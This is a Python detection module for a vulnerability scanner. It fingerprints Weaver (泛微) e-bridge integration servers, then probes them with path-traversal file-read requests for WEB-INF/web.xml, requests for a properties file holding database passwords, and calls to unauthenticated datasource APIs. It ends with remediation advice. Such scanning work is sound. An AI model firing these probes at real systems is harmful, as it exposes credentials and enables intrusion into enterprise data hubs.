"""泛微 e-bridge 检测 POC

泛微 e-bridge 是泛微的异构系统集成平台，用于连接 ERP/HR/CRM 等系统，
在企业/政府信息化架构中处于核心数据枢纽位置。
覆盖：
  - 任意文件读取 (路径穿越)
  - 未授权 API 访问
  - 数据库配置泄露
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class WeaverEBridgePOC(BasePOC):
    tags = ["weaver", "ebridge", "integration", "java", "info_leak", "cms"]
    name = "泛微 e-bridge 任意文件读取"
    severity = SEVERITY_CRITICAL
    category = "信息泄露"

    FINGERPRINT_PATHS = [
        "/", "/ebridge/", "/ebridge/index.jsp",
        "/ebridge/login.jsp", "/ebridge/portal/",
        "/ebridge/js/", "/ebridge/images/",
    ]

    VULN_PATHS = [
        # 任意文件读取（路径穿越）
        ("/ebridge/upload/FileDownload?filePath=../../WEB-INF/web.xml",
         ["<servlet", "web-app"], "任意文件读取 WEB-INF/web.xml"),
        ("/ebridge/controller/fileDownload.do?filePath=../../WEB-INF/web.xml",
         ["<servlet"], "fileDownload.do 任意文件读取"),
        ("/ebridge/rest/file/download?path=../../WEB-INF/web.xml",
         ["<servlet"], "REST file download 任意文件读取"),
        # 敏感信息
        ("/ebridge/WEB-INF/web.xml", ["<servlet", "web-app"], "WEB-INF/web.xml 直接暴露"),
        ("/ebridge/WEB-INF/classes/weaver.properties", ["password", "jdbc", "weaver"], "weaver.properties 配置"),
        # API 接口
        ("/ebridge/rest/api/datasource/list", ["datasource", "list", "jdbc"], "数据源列表 API"),
        ("/ebridge/rest/api/interface/list", ["interface", "list"], "集成接口列表"),
        # 集成服务
        ("/ebridge/services/", ["service", "wsdl"], "WebService 服务列表"),
    ]

    EB_INDICATORS = [
        "ebridge", "weaver",
        "泛微", "e-bridge",
        "ebridge/portal",
        "集成平台",
        "/ebridge/",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_eb = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue
            combined = text + str(headers)

            if any(ind.lower() in combined.lower() for ind in self.EB_INDICATORS):
                is_eb = True
                break

            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["EBRIDGE", "WEAVER_EB", "EB_"]):
                    is_eb = True
                    break

            if is_eb:
                break

        if not is_eb:
            return None

        self.logger.log("  [e-bridge] 检测到泛微 e-bridge，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:300]})

        if findings:
            detail_lines = [f"泛微 e-bridge 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 升级 e-bridge 到最新版本\n"
                    "2. 修复文件下载接口的路径穿越漏洞\n"
                    "3. 对 REST API 添加认证和授权\n"
                    "4. 禁止直接访问 WEB-INF 目录\n"
                    "5. 禁用不必要的 WebService 服务接口"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为泛微 e-bridge，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="泛微 e-bridge 指纹已确认",
            solution="确认版本后查找对应 CVE，升级到最新安全补丁版本",
        ))
        return True
